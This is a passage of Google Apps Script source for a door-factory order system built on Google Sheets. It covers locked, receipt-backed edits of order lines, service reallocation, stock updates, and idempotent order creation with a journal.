   patches.push({role:'item',sheetId:b.itemSheetId,rowIndex:b.itemRowIndices[idx],before:original.slice(),after:made,allowedColumns:[10,12]});
   splits[idx]={made:made,remainder:next,allocation:ch.serviceAllocation||{}};appends.push({sheetId:b.itemSheetId,row:next.slice()});rows[idx]=made;rows.push(next.slice());
  }else patches.push({role:'item',sheetId:b.itemSheetId,rowIndex:b.itemRowIndices[idx],before:old.slice(),after:next,allowedColumns:[6,7,8,14,15,16,17,19,21,22,23],artworkValidated:!!(ch.fields.printArt||ch.fields.engraveArt)});
 });
 // Services carry group-level size, not a Door line identifier. Migrate only
 // when every door of the old key moves together to one unchanged-cut key.
 // Partial allocations remain ambiguous and are rejected, never guessed.
 var key=function(r){return String(r[6])+'|'+(Number(r[19])||'');};
 b.items.forEach(function(service,si){
  if(['CUT','WOOD','PRINT'].indexOf(String(service[5]))<0)return;
  if(env.cutApproved&&String(service[5])==='CUT'&&env.cutServiceIndex===si)return;
  var serviceIdentity=service;
  if(!Number(service[19])&&String(service[6]||'')){
   // Version62 omitted WOOD/PRINT height cells. Recover only an exact title
   // suffix matching one unambiguous door-size group, never width alone.
   var titleMatch=String(service[4]).match(/^.*?\s[—-]\s(.*)$/),candidates={};
   if(titleMatch)b.items.forEach(function(r){
    if(String(r[3])!=='Door'||String(r[6])!==String(service[6]))return;
    var expected=sizeLabel294_(r);
    if(titleMatch[1]===expected)candidates[key(r)]=r;
   });
   var found=Object.keys(candidates);if(found.length===1){serviceIdentity=service.slice();serviceIdentity[19]=candidates[found[0]][19];}
  }
  var sk=key(serviceIdentity),members=[];b.items.forEach(function(r,i){if(String(r[3])==='Door'&&key(r)===sk)members.push(i);});
  if(!members.length&&b.items.some(function(r,i){return String(r[3])==='Door'&&key(rows[i])!==key(r);}))throw Error('SERVICE_RECONCILIATION_REQUIRED');
  var splitMembers=members.filter(function(i){return !!splits[i];});
  if(splitMembers.length){
   if(members.length!==1||splitMembers.length!==1||Number(service[18])>0)throw Error('SPLIT_SERVICE_RECONCILIATION_REQUIRED');
   var split=splits[members[0]],madeService=service.slice(),restService=service.slice();
   var serviceRemainder=Number(service[10])===Number(b.items[members[0]][10])?split.remainder[10]:Number(split.allocation[si]);
   if(!Number.isInteger(serviceRemainder)||serviceRemainder<0||serviceRemainder>Number(split.remainder[10])||Number(service[10])-serviceRemainder>Number(split.made[10])||serviceRemainder>Number(service[10]))throw Error('SERVICE_ALLOCATION_REQUIRED');
   madeService[10]=Number(service[10])-serviceRemainder;madeService[12]=Math.round(Number(service[11])*madeService[10]*100)/100;
   restService[10]=serviceRemainder;restService[12]=Math.round((Number(service[12])-madeService[12])*100)/100;restService[6]=split.remainder[6];restService[18]=0;
   var splitPrefix=String(service[4]).match(/^(.*?\s[—-]\s)/);if(!splitPrefix)throw Error('SERVICE_TITLE_REVIEW_REQUIRED');
   restService[4]=splitPrefix[1]+sizeLabel294_(split.remainder);
   if(String(service[5])==='CUT')restService[19]=split.remainder[19];
   patches.push({role:'item',sheetId:b.itemSheetId,rowIndex:b.itemRowIndices[si],before:service.slice(),after:madeService,allowedColumns:[10,12]});
   if(serviceRemainder>0)appends.push({sheetId:b.itemSheetId,row:restService,serviceSplit:true});rows[si]=madeService;rows.push(restService);return;
  }
  var anyChanged=members.some(function(i){return key(rows[i])!==key(b.items[i]);});
  if(!anyChanged){
   if(!String(service[6]||'')&&b.items.some(function(r,i){return String(r[3])==='Door'&&key(rows[i])!==key(r);}))throw Error('SERVICE_RECONCILIATION_REQUIRED');
   return;
  }
  var destinations={};members.forEach(function(i){destinations[key(rows[i])]=true;});
  if(Object.keys(destinations).length!==1||Object.keys(destinations)[0]===sk)throw Error('SERVICE_RECONCILIATION_REQUIRED');
  if(Number(service[18])>0)throw Error('SERVICE_PRODUCTION_REVIEW_REQUIRED');
  var target=rows[members[0]],oldQty=members.reduce(function(n,i){return n+(Number(b.items[i][10])||0);},0);
  if((Number(service[10])||0)>oldQty)throw Error('SERVICE_QTY_REVIEW_REQUIRED');
  // Joining a different existing size group would merge optional selections.
  if(b.items.some(function(r,i){return String(r[3])==='Door'&&members.indexOf(i)<0&&key(r)===key(target);}))throw Error('SERVICE_RECONCILIATION_REQUIRED');
  var after=service.slice();after[6]=target[6];
  var title=String(service[4]),prefix=title.match(/^(.*?\s[—-]\s)/);
  if(!prefix)throw Error('SERVICE_TITLE_REVIEW_REQUIRED');
  dimensionView294_(target);
  after[4]=prefix[1]+sizeLabel294_(target);
  if(String(service[5])==='CUT')after[19]=target[19];
  rows[si]=after;
  patches.push({role:'item',sheetId:b.itemSheetId,rowIndex:b.itemRowIndices[si],before:service.slice(),after:after,allowedColumns:[4,6,19]});
 });
 var consumed={};
 b.stock.forEach(function(r,i){
  var key=env.doorCode(r[0])+'|'+String(r[1]).trim();
  if(STOCK_MANUAL_ONLY_294||!stockDelta[key]||consumed[key])return;consumed[key]=true;
  var after=r.slice();after[2]=(Number(r[2])||0)+stockDelta[key];
  patches.push({role:'stock',sheetId:b.stockSheetId,rowIndex:b.stockRowIndices[i],before:r.slice(),after:after,allowedColumns:[2]});
 });
 return {rows:patches,appends:appends,projectedItems:rows,untrackedStockKeys:Object.keys(stockDelta).filter(function(k){return stockDelta[k]&&!consumed[k];})};
}
function prepareFactoryEdit294_(request,env){
 if(!env.hasLock())throw Error('WRITE_LOCK_REQUIRED');
 if(!env.authorized(request))throw Error('ADMIN_REQUIRED');
 var before=env.readOrder(request.id);
 if(!before||env.hash(before)!==request.expectedOrderHash)throw Error('ORDER_CHANGED');
 var plan=buildFactoryEditPlan294_(before,request.changes,env);
 plan.opId=request.opId;plan.digest=env.hash({before:before,changes:request.changes});
 return plan;
}

function assertSplitServices294_(b,index,allocation){
 allocation=allocation||{};
 var door=b.items[index],key=String(door[6])+'|'+(Number(door[19])||'');
 b.items.forEach(function(r){
  if(['CUT','WOOD','PRINT'].indexOf(String(r[5]))<0)return;
  if(String(r[6])!==String(door[6]))throw Error('SPLIT_SERVICE_RECONCILIATION_REQUIRED');
  var height=Number(r[19])||0;
  if(!height){var match=String(r[4]).match(/^.*?\s[—-]\s(.*)$/),expected=sizeLabel294_(door);if(!match||match[1]!==expected)throw Error('SPLIT_SERVICE_RECONCILIATION_REQUIRED');height=Number(door[19])||0;}
  if(String(r[6])+'|'+height!==key)throw Error('SPLIT_SERVICE_RECONCILIATION_REQUIRED');
  var members=b.items.filter(function(x){return String(x[3])==='Door'&&String(x[6])+'|'+(Number(x[19])||'')===key;});
  if(members.length!==1||Number(r[18])>0)throw Error('SPLIT_SERVICE_RECONCILIATION_REQUIRED');
  if(Number(r[10])!==Number(door[10])){var si=b.items.indexOf(r),q=Number(allocation[si]);if(!Object.prototype.hasOwnProperty.call(allocation,si)||!Number.isInteger(q)||q<0||q>Number(door[10])-Number(door[18])||q>Number(r[10])||Number(r[10])-q>Number(door[18]))throw Error('SERVICE_ALLOCATION_REQUIRED');}
 });return true;
}

/* PRIVATE EXECUTION CANDIDATE. Not deployed. Requires Sheets advanced service.
 * Caller builds a server-side plan under the script lock from freshly read rows.
 * Do not accept plan cell coordinates, prices, progress, or stock values from a browser.
 * Sheets batchUpdate commits cells + receipt atomically in one spreadsheet.
 * Drive image staging, notification and cleanup are excluded from this transaction.
 */
function executeEditBatch294_(plan,env){
 if(!env.hasLock())throw Error('WRITE_LOCK_REQUIRED');
 if(!plan||!plan.opId||!Array.isArray(plan.rows)||!plan.rows.length)throw Error('INVALID_PLAN');
 var prior=env.receipt(plan.opId);
 if(prior){if(prior.digest!==plan.digest)throw Error('OP_CONFLICT');return prior;}
 var requests=[],seen={};
 plan.rows.forEach(function(p){
  var key=p.sheetId+':'+p.rowIndex;
  if(seen[key])throw Error('DUPLICATE_TARGET');seen[key]=true;
  var live=env.readRow(p.sheetId,p.rowIndex);
  if(JSON.stringify(live)!==JSON.stringify(p.before))throw Error('ROW_CHANGED');
  if(p.before.length!==p.after.length)throw Error('SCHEMA_CHANGED');
  for(var c=0;c<p.before.length;c++){
   if(JSON.stringify(p.before[c])===JSON.stringify(p.after[c]))continue;
   if(p.allowedColumns.indexOf(c)<0)throw Error('PROTECTED_COLUMN');
   if(p.role==='item'&&([0,18].indexOf(c)>=0||([22,23].indexOf(c)>=0&&!p.artworkValidated)))throw Error('PROTECTED_ITEM_FIELD');
   var v=p.after[c],cell={};
   if(v!==''&&v!==null){
    if(typeof v==='number'){if(!isFinite(v))throw Error('INVALID_VALUE');cell.userEnteredValue={numberValue:v};}
    else if(typeof v==='boolean')cell.userEnteredValue={boolValue:v};
    else cell.userEnteredValue={stringValue:String(v)};
   }
   requests.push({updateCells:{range:{sheetId:p.sheetId,startRowIndex:p.rowIndex,endRowIndex:p.rowIndex+1,startColumnIndex:c,endColumnIndex:c+1},rows:[{values:[cell]}],fields:'userEnteredValue'}});
  }
 });
 (plan.appends||[]).forEach(function(a){
  if(!a.row||a.row.length<24||(a.serviceSplit?['CUT','WOOD','PRINT'].indexOf(String(a.row[5]))<0:String(a.row[3])!=='Door')||Number(a.row[18])!==0||!(Number(a.row[10])>0))throw Error('INVALID_SPLIT_APPEND');
  requests.push({appendCells:{sheetId:a.sheetId,rows:[{values:a.row.map(function(v){return v===''||v===null?{}:{userEnteredValue:typeof v==='number'?{numberValue:v}:typeof v==='boolean'?{boolValue:v}:{stringValue:String(v)}};})}],fields:'userEnteredValue'}});
 });
 if(!requests.length)throw Error('NO_CHANGES');
 var receipt={opId:plan.opId,digest:plan.digest,state:'COMPLETE'};
 requests.push(env.receiptAppendRequest(receipt));
 // This is the only mutation. A lost response is reconciled via receipt read, not
 // by resending a stock delta. All requests are one Sheets batch, no Drive writes.
 env.batch(requests);
 var stored=env.receipt(plan.opId);
 if(!stored||stored.digest!==plan.digest)throw Error('COMMIT_UNCONFIRMED_REVIEW_ONLY');
 return stored;
}
// Production adapter preparation, intentionally not wired into doGet/doPost.
function editBatchAdapter294_(bookId,receiptSheetId,readReceipt,readRow){
 return {
  hasLock:function(){return LockService.getScriptLock().hasLock();},
  receipt:readReceipt,readRow:readRow,
  receiptAppendRequest:function(r){return {appendCells:{sheetId:receiptSheetId,rows:[{values:[r.opId,r.digest,r.state].map(function(v){return {userEnteredValue:{stringValue:v}};})}],fields:'userEnteredValue'}};},
  batch:function(requests){return Sheets.Spreadsheets.batchUpdate({requests:requests},bookId);}
 };
}

/* Private Apps Script glue. Not deployed. Both snapshot and commit authenticate.
 * Requires a pre-created Factory_Edit_Receipts_V294 sheet in the same book.
 * Enabling is a separate user deployment decision, not performed by this file.
 */
var HEAD_FACTORY_RECEIPTS294_=['Operation','Digest','State'];
function factoryHash294__orig_(x){return artHex_(Utilities.computeDigest(Utilities.DigestAlgorithm.SHA_256,JSON.stringify(x),Utilities.Charset.UTF_8));}
function factorySnapshot294_(id){
 var ss=SpreadsheetApp.getActiveSpreadsheet(),o=ss.getSheetByName(SHEET_ORDERS),i=ss.getSheetByName(SHEET_ITEMS),s=ss.getSheetByName(SHEET_STOCK);
 if(!o||!i||!s)throw Error('REQUIRED_SHEET_MISSING');
 [[SHEET_ORDERS,HEAD_ORDERS],[SHEET_ITEMS,HEAD_ITEMS],[SHEET_STOCK,HEAD_STOCK]].forEach(function(pair){try{schemaRead294_(ss,pair[0],pair[1]);}catch(e){throw Error('EDIT_SCHEMA_REVIEW_REQUIRED: '+String(e.message||e));}});
 var row=findRow_(o,id);if(row<2)throw Error('ORDER_NOT_FOUND');
 var order=o.getRange(row,1,1,o.getLastColumn()).getValues()[0];
 var got=itemRowsFor_(i,id),items=got.rowNums.map(function(r){return i.getRange(r,1,1,i.getLastColumn()).getValues()[0];});
 var stock=s.getLastRow()>1?s.getRange(2,1,s.getLastRow()-1,s.getLastColumn()).getValues():[];
 return {id:id,status:String(order[COL_STATUS-1]),summary:order,summaryRowIndex:row-1,summarySheetId:o.getSheetId(),items:items,itemRowIndices:got.rowNums.map(function(r){return r-1;}),itemSheetId:i.getSheetId(),stock:stock,stockSheetId:s.getSheetId(),stockRowIndices:stock.map(function(_,idx){return idx+1;})};
}
function factoryReceipt294_(sh,id){
 if(sh.getLastRow()<2)return null;
 var found=sh.getRange(2,1,sh.getLastRow()-1,3).getValues().filter(function(r){return String(r[0])===String(id);});
 if(found.length>1)throw Error('DUPLICATE_RECEIPT_REVIEW');
 return found.length?{opId:found[0][0],digest:found[0][1],state:found[0][2]}:null;
}
function handleFactoryEdit294_(e){
 if(!checkAdminPw_(e.parameter.pw,e.parameter.dev))return {ok:false,error:adminPwError_()};
 if(PropertiesService.getScriptProperties().getProperty('FACTORY_EDIT_294_ENABLED')!=='REVIEWED')return {ok:false,error:'مسار التعديل الآمن لم يُفعّل بعد'};
 var lock=LockService.getScriptLock();perfWait_(lock,20000);
 try{
  var ss=SpreadsheetApp.getActiveSpreadsheet(),p=e.parameter;
  if(p.action==='factoryEditSnapshot294'){
   if(!artOrderValid_(p.id))throw Error('INVALID_ID');
   var b=factorySnapshot294_(p.id);
   return {ok:true,services:b.items.map(function(r,i){return {index:i,code:r[5],title:r[4],qty:Number(r[10])||0,price:Number(r[11])||0};}).filter(function(r){return isServiceCode_(r.code);}),hash:factoryHash294_(b),items:b.items.map(function(r){var dims=dimensionView294_(r);return {hash:factoryHash294_(r),sizeMode:dims.sizeMode,w:dims.w,doorHeight:dims.doorHeight,frame:r[14],frameHeight:r[16],dbror:r[15],millEn:r[8],note:r[21],printArt:r[22],engraveArt:r[23],produced:Number(r[18])||0};})};
  }
  var request=JSON.parse(String(p.request||'{}'));
  if(!artOrderValid_(request.id)||!/^edit294_[a-f0-9]{32}$/.test(String(request.opId||'')))throw Error('INVALID_REQUEST');
  var receiptSheet=ss.getSheetByName('Factory_Edit_Receipts_V294');if(!receiptSheet)throw Error('RECEIPT_SETUP_REQUIRED');
  var heads=receiptSheet.getRange(1,1,1,3).getValues()[0];if(JSON.stringify(heads)!==JSON.stringify(HEAD_FACTORY_RECEIPTS294_))throw Error('RECEIPT_SCHEMA_MISMATCH');
  var digest=factoryHash294_({id:request.id,base:request.expectedOrderHash,changes:request.changes,cutHistory:request.cutHistory||'',cutApproval:request.cutApproval||null});
  var prior=factoryReceipt294_(receiptSheet,request.opId);
  if(prior){if(prior.digest!==digest)throw Error('OP_CONFLICT');return {ok:true,receipt:prior};}
  if(p.action==='factoryEditReceipt294')return {ok:true,receipt:null};
  var env={hasLock:function(){return lock.hasLock();},authorized:function(){return true;},hash:factoryHash294_,doorCode:doorCode_,readOrder:factorySnapshot294_,artworkAllowed:function(index,field,ref){return assertArtStage294_(request,index,field,ref);}};
  var fresh=factorySnapshot294_(request.id),cutQuote=null;
  if(request.cutApproval){if(!Array.isArray(request.changes)||request.changes.length!==1)throw Error('CUT_SINGLE_ITEM_REVIEW_ONLY');cutQuote=cutReviewQuote294_(fresh,Number(request.changes[0].index),request.changes[0].fields,request.cutHistory||'',cutCurrentPrice294_());validateCutReview294_(cutQuote,request.cutApproval,factoryHash294_);env.cutApproved=true;env.cutServiceIndex=cutQuote.serviceIndex;}
  var plan=prepareFactoryEdit294_(request,env);if(cutQuote)applyCutQuotePlan294_(fresh,request,plan,cutQuote);plan.digest=digest;
  var adapter=editBatchAdapter294_(ss.getId(),receiptSheet.getSheetId(),function(id){return factoryReceipt294_(receiptSheet,id);},function(sheetId,rowIndex){var sheet=ss.getSheets().filter(function(x){return x.getSheetId()===sheetId;})[0];if(!sheet)throw Error('SHEET_CHANGED');return sheet.getRange(rowIndex+1,1,1,sheet.getLastColumn()).getValues()[0];});
  return {ok:true,receipt:executeEditBatch294_(plan,adapter)};
 }catch(err){return {ok:false,error:String(err.message||err)};}
 finally{lock.releaseLock();}
}
// Integration point in doGet, before legacy newOrder:
// if(action==='factoryEditSnapshot294'||action==='factoryEditCommit294')return reply(handleFactoryEdit294_(e),cb);
// No legacy cancelOrder/newOrder path is called by this handler.

/* PRIVATE create-only candidate. No legacy saveOrder_, deletes or notifications.
 * Caller owns script lock and schema validation. One Sheets batch includes
 * summary, all items, stock changes, receipt and display-number counter cell.
 */
function createRows294_(o,env){
 v408AuditTotal_(o, o.items || []);   // v408
 var when=o.ts?new Date(o.ts):new Date(),ds=Utilities.formatDate(when,TZ,'yyyy-MM-dd'),tm=Utilities.formatDate(when,TZ,'HH:mm'),qty=0,rods=0;
 (o.items||[]).forEach(function(it){if(isServiceCode_(it.code))return;var q=Number(it.qty)||0;if(it.kind==='frame'||it.kind==='bror')rods+=it.isSet?q*3:q;else qty+=q;});
 if(o.replacesId||o.displayNo||o.editCount)throw Error('NEW_ONLY_NO_REPLACEMENT');
 var due=cleanIsoDate_(o.dueDate)||addDaysIso_(ds,DUE_DEFAULT_DAYS_),no=env.nextDisplay;
 var summary=[o.id,ds,tm,sanitizeCell_(o.name||''),"'"+(o.phone||''),o.region||'',warehouseEn_(o.warehouse),qty,rods,Number(o.total)||0,'New','',PRICE_NOTE,o.msg||'','','',sanitizeCell_(o.customer||''),sanitizeCell_(o.note||''),o.customerPhone||'','', '',no,0,'',due,sanitizeCell_(o.customerRegion||''),'',''];
 var lines=(o.items||[]).map(function(it){var door=it.kind==='door',rod=it.kind==='frame'||it.kind==='bror',price=door?Number(it.unitPrice)||0:Number(it.price)||0,q=Number(it.qty)||0;
 var type=door?'Door':({frame:'Frame',bror:'Bror',mabra:'Mabra',panel:'Panel',strip:'Strip',veneer:'Veneer'})[it.kind]||'Accessory';
 var unit=door?'door':it.isSet?'set':it.customSet?'rods':rod?'rod '+(it.rodCm||220)+'cm':it.unit||'pc';
 return sanitizeRow_([o.id,ds,sanitizeCell_(o.name||''),type,it.titleEn||it.title||'',it.code||'',door?(it.sizeEn||it.sizeTxt||''):it.spec||'',door?[(it.frame?it.frame+' cm frame'+(it.frameHeight?' (h:'+it.frameHeight+'cm)':''):''),(it.dbror?'bror '+it.dbror:'')].filter(function(x){return x;}).join(' + ')+((it.frame||it.dbror)?' (included, no charge)':''):'',door?it.millEn||'':'',unit,q,price,Math.round(price*q*100)/100,'Y',door?it.frame||'':'',door?it.dbror||'':'',door?it.frameHeight||'':'',door?it.w||'':'',0,(door||String(it.code||'')===CUT_SERVICE_CODE_)?it.doorHeight||'':'',rod?it.doorW||'':'',sanitizeCell_(it.note||''),door?String(it.printArt||''):'',door?String(it.engraveArt||''):'']);
 });
 return {summary:sanitizeRow_(summary),items:lines,displayNo:no,editCount:0,due:due};
}
function createCell294_(v){return v===''||v===null||typeof v==='undefined'?{}:{userEnteredValue:typeof v==='number'?{numberValue:v}:typeof v==='boolean'?{boolValue:v}:{stringValue:String(v)}};}
function appendRows294_(sheetId,rows){return {appendCells:{sheetId:sheetId,rows:rows.map(function(r){return {values:r.map(createCell294_)};}),fields:'userEnteredValue'}};}
function permErr294_(m){var e=new Error(m);e.permanent294=true;return e;}
function journalGate294_(env,o,token,digest){
 var jr=env.journalGet?env.journalGet(o.id):null;if(!jr)return null;
 if(jr.digest!==digest||jr.token!==token)throw permErr294_('CREATE_CONFLICT');
 var rec=function(x){return {id:o.id,token:token,digest:digest,state:'COMPLETE',displayNo:x.displayNo,editCount:x.editCount||0,due:x.due};};
 if(jr.state==='COMMITTED')return rec(jr);
 // STARTED: we hold the lock. A fresh read can only CONFIRM a write. Absence never clears it: an earlier request that timed out may still complete, and Google documents no bound on that. Only a manual review clears STARTED.
 var seen=null,bad=!env.verifyFresh;if(!bad){try{seen=env.verifyFresh(o.id);}catch(e){bad=true;}}
 if(!bad&&seen){if(seen.digest!==digest||seen.token!==token)throw permErr294_('CREATE_CONFLICT');
  try{env.journalPut(o.id,{token:token,digest:digest,state:'COMMITTED',displayNo:jr.displayNo,due:jr.due,editCount:jr.editCount});}catch(e){}return rec(jr);}
 throw Error('CREATE_IN_DOUBT_REVIEW');
}
function commitWithJournal294_(env,o,token,digest,requests,out){
 var meta={token:token,digest:digest,state:'STARTED',displayNo:out.displayNo,due:out.due,editCount:out.editCount||0};
 if(env.journalPut)env.journalPut(o.id,meta); // failure here propagates: nothing has been written yet
 try{env.batch(requests);}catch(eB){
  if(!env.verifyFresh)throw eB;var seen,bad=false;try{seen=env.verifyFresh(o.id);}catch(eV){bad=true;}
  if(!bad&&seen&&seen.digest===digest&&seen.token===token){/* applied despite the error: fall through as committed */}
  else if(!bad&&seen===null&&env.isDefiniteReject&&env.isDefiniteReject(eB)&&env.journalClear){env.journalClear(o.id);throw eB;} // only a validation failure (documented: nothing applied) allows a retry
  else throw Error('CREATE_IN_DOUBT_REVIEW');}
 if(env.journalPut){meta.state='COMMITTED';try{env.journalPut(o.id,meta);}catch(eJ){/* stays STARTED: recovered later by journalGate294_ via a fresh read */}}
 if(env.afterCommit){try{env.afterCommit(o);}catch(eAC){}}
 var stored=null;try{stored=env.receipt(o.id);}catch(eR){}
 if(stored&&stored.digest===digest)return stored;
 return {id:o.id,token:token,digest:digest,state:'COMPLETE',displayNo:out.displayNo,editCount:out.editCount||0,due:out.due};
}
function atomicCreate294_(o,token,env){
 if(!env.hasLock())throw Error('WRITE_LOCK_REQUIRED');
 if(!artOrderValid_(o.id)||!/^create294_[a-f0-9]{32}$/.test(String(token)))throw permErr294_('INVALID_CREATE_ID');
 var digest=env.hash(o),prior=env.receipt(o.id);
 if(prior){if(prior.digest!==digest||prior.token!==token)throw permErr294_('CREATE_CONFLICT');return prior;}
 var jp=journalGate294_(env,o,token,digest);if(jp)return jp;
 if(env.rateAllowed&&!env.rateAllowed())throw Error('CREATE_RATE_LIMIT');
 try{env.assertAbsent(o.id);}catch(eAbsent){eAbsent.permanent294=true;throw eAbsent;} // Rejects summary, orphan lines, claimed IDs, no adoption.
 var err=orderShapeError_(o);if(err)throw permErr294_(err);
 var next=env.nextDisplay();if(!Number.isSafeInteger(next)||next<1)throw Error('DISPLAY_COUNTER_REVIEW');
 var out=createRows294_(o,{nextDisplay:next}),delta={},used={},requests=[];
 requests.push(appendRows294_(env.ordersSheetId,[out.summary]));requests.push(appendRows294_(env.itemsSheetId,out.items));
 (o.items||[]).forEach(function(it){if(it.kind!=='door')return;var code=doorCode_(it.code),w=String(it.w||'').trim(),q=Number(it.qty)||0;if(code&&w&&q)delta[code+'|'+w]=(delta[code+'|'+w]||0)-q;});
 if(STOCK_MANUAL_ONLY_294)delta={};env.stock.forEach(function(r,i){var key=doorCode_(r[0])+'|'+String(r[1]).trim();if(!delta[key]||used[key])return;used[key]=true;
 requests.push({updateCells:{range:{sheetId:env.stockSheetId,startRowIndex:env.stockRowIndices[i],endRowIndex:env.stockRowIndices[i]+1,startColumnIndex:2,endColumnIndex:4},rows:[{values:[createCell294_((Number(r[2])||0)+delta[key]),createCell294_(env.nowText)]}],fields:'userEnteredValue'}});
 });
 requests.push(env.counterRequest(next));
 if(env.notificationRequest)requests.push(env.notificationRequest(o,out,qtyForNotification294_(o)));
 var receipt={id:o.id,token:token,digest:digest,state:'COMPLETE',displayNo:out.displayNo,editCount:0,due:out.due};requests.push(env.receiptRequest(receipt));
  return commitWithJournal294_(env,o,token,digest,requests,out);
}

function qtyForNotification294_(o){var qty=0,rods=0;(o.items||[]).forEach(function(it){if(isServiceCode_(it.code))return;var q=Number(it.qty)||0;if(it.kind==='frame'||it.kind==='bror')rods+=it.isSet?q*3:q;else qty+=q;});return {qty:qty,rods:rods};}

/* PRIVATE activation migration. Existing sheets are read, never auto-created.
 * Create_Receipts_V294 columns: ID,Token,Digest,State,Display No,Edit Count,Due.
 * Create_Counter_V294 A1: Last Display No; A2: last used number.
 */
var HEAD_CREATE_RECEIPTS294_=['ID','Token','Digest','State','Display No','Edit Count','Due'];
function createReceipt294__orig_(sh,id){
 if(sh.getLastRow()<2)return null;
 var all=sh.getRange(2,1,sh.getLastRow()-1,7).getValues().filter(function(r){return String(r[0])===String(id);});
 if(all.length>1)throw Error('DUPLICATE_CREATE_RECEIPT_REVIEW');
 if(!all.length)return null;var r=all[0];return {id:r[0],token:r[1],digest:r[2],state:r[3],displayNo:r[4],editCount:r[5],due:r[6]};
}
function schemaRead294__orig_(ss,name,headers){
 var sh=ss.getSheetByName(name);if(!sh)throw Error('CREATE_SETUP_REQUIRED');
 var actual=sh.getRange(1,1,1,headers.length).getValues()[0];
 if(JSON.stringify(actual)!==JSON.stringify(headers)){
  var core=(name===SHEET_ORDERS&&headers===HEAD_ORDERS)||(name===SHEET_ITEMS&&headers===HEAD_ITEMS);
  var legacy=core?artLegacyHeaderSpan_(name,actual):null;
  if(!legacy)throw Error('CREATE_SCHEMA_MISMATCH');
  for(var col=0;col<headers.length;col++)if(!(col>=legacy.first&&col<legacy.last)&&String(actual[col]||'')!==String(headers[col]||''))throw Error('CREATE_SCHEMA_MISMATCH');
  // Existing v62 compatibility validates discriminator values in ALL occupied
  // rows. Exact legacy labels alone never authorize a reordered data layout.
  artValidateLegacyRows_(name,sh);
 }
 return sh;
}
/* v331c: idempotency journal + fresh reads. LOCAL CANDIDATE, mock-tested only, not run on Google.
 * Journal lives in Script Properties (strongly consistent inside the lock), so a stale
 * SpreadsheetApp read can never make a retry write the same order again.
 * Keys J294_<id>, pruned after 14 days. COMMITTED also advances ORDER_DISPLAY_NO_SEQ. */
function isDefiniteReject294_(e){var m=String(e&&e.message||e);return /failed with error: (Invalid requests|Invalid value|Invalid JSON payload|Unable to parse range|Requested entity was not found)/i.test(m);} // Sheets documents: an invalid request fails entirely and nothing is applied. Every other error (timeout, 5xx, network, unknown text) stays IN_DOUBT.
function journalMaxDisplay294_(){var all=PropertiesService.getScriptProperties().getProperties(),mx=0;Object.keys(all).forEach(function(k){if(k.indexOf('J294_')!==0)return;try{var n=Number(JSON.parse(all[k]).displayNo)||0;if(n>mx)mx=n;}catch(e){}});return mx;}
function nextDisplay294_(counterVal,sheetMax){var seq=0;try{seq=Number(PropertiesService.getScriptProperties().getProperty('ORDER_DISPLAY_NO_SEQ'))||0;}catch(e){}
 return Math.max(Number(counterVal)||0,seq,Number(sheetMax)||0,journalMaxDisplay294_())+1;} // every source may be stale or unavailable; the max of all of them (journal includes STARTED reservations) is used
function journalGet294_(id){var v=PropertiesService.getScriptProperties().getProperty('J294_'+id);if(!v)return null;try{return JSON.parse(v);}catch(e){throw Error('CREATE_JOURNAL_REVIEW');}}
function journalPut294_(id,j){var sp=PropertiesService.getScriptProperties();j.ts=Date.now();sp.setProperty('J294_'+id,JSON.stringify(j));
 if(j.state!=='COMMITTED')return;
 try{var cur=Number(sp.getProperty('ORDER_DISPLAY_NO_SEQ'))||0;if(Number(j.displayNo)>cur)sp.setProperty('ORDER_DISPLAY_NO_SEQ',String(j.displayNo));}catch(e){} // best effort: the sheet counter and max display no. are the primary sources
 journalPrune294_(sp,id);}
function journalPrune294_(sp,keep){try{var all=sp.getProperties(),cut=Date.now()-14*86400000,n=0,mxk=null,mx=-1;
 Object.keys(all).forEach(function(k){if(k.indexOf('J294_')!==0)return;try{var d=Number(JSON.parse(all[k]).displayNo)||0;if(d>mx){mx=d;mxk=k;}}catch(e){}});
 Object.keys(all).forEach(function(k){if(k.indexOf('J294_')!==0)return;n++;if(k==='J294_'+keep||k===mxk)return;var x;try{x=JSON.parse(all[k]);}catch(e){return;}if(x&&x.state==='COMMITTED'&&Number(x.ts)<cut){sp.deleteProperty(k);n--;}});
 if(n>1500)throw Error('JOURNAL_QUOTA_REVIEW');}catch(e){if(String(e.message)==='JOURNAL_QUOTA_REVIEW')throw e;}} // STARTED entries are never pruned; the entry with the highest display no. is kept so the counter fallback survives
function journalClear294_(id){PropertiesService.getScriptProperties().deleteProperty('J294_'+id);}
function freshReceipt294_(ssId,id){
 var r=Sheets.Spreadsheets.Values.get(ssId,'Create_Receipts_V294!A2:G');var rows=(r&&r.values||[]).filter(function(x){return String(x[0])===String(id);});
 if(rows.length>1)throw Error('DUPLICATE_CREATE_RECEIPT_REVIEW');if(!rows.length)return null;var x=rows[0];
 return {id:x[0],token:x[1],digest:x[2],state:x[3],displayNo:x[4],editCount:x[5],due:x[6]};
}

function handleAtomicCreate294_(p){
 if(PropertiesService.getScriptProperties().getProperty('ATOMIC_CREATE_294_ENABLED')!=='REVIEWED')return {ok:false,error:'ATOMIC_CREATE_DISABLED'};
 var lock=LockService.getScriptLock();perfWait_(lock,20000);
 try{
  var ss=SpreadsheetApp.getActiveSpreadsheet(),rs=schemaRead294_(ss,'Create_Receipts_V294',HEAD_CREATE_RECEIPTS294_),token=String(p.token||'');
  if(!/^create294_[a-f0-9]{32}$/.test(token)||!artOrderValid_(p.id))throw Error('INVALID_CREATE_ID');
  if(p.action==='createReceipt294'){
   var receipt=createReceipt294_(rs,p.id);if(!receipt)return {ok:true,receipt:null};
   if(!artEqual_(receipt.token,token)||!artEqual_(receipt.digest,String(p.digest||'')))throw Error('CREATE_PROOF_MISMATCH');
   return {ok:true,receipt:{id:receipt.id,state:receipt.state,displayNo:receipt.displayNo,editCount:receipt.editCount,due:receipt.due}};
  }
  var o=typeof p.order==='string'?JSON.parse(p.order):p.order;if(!o||String(o.id)!==String(p.id))throw Error('INVALID_CREATE_ID');
  var os=schemaRead294_(ss,SHEET_ORDERS,HEAD_ORDERS),is=schemaRead294_(ss,SHEET_ITEMS,HEAD_ITEMS),stock=schemaRead294_(ss,SHEET_STOCK,HEAD_STOCK),counter=schemaRead294_(ss,'Create_Counter_V294',['Last Display No']);
  var notificationSheet=schemaRead294_(ss,'Create_Notifications_V294',['ID','State','Payload','Display No','Due','Qty','Rods']);
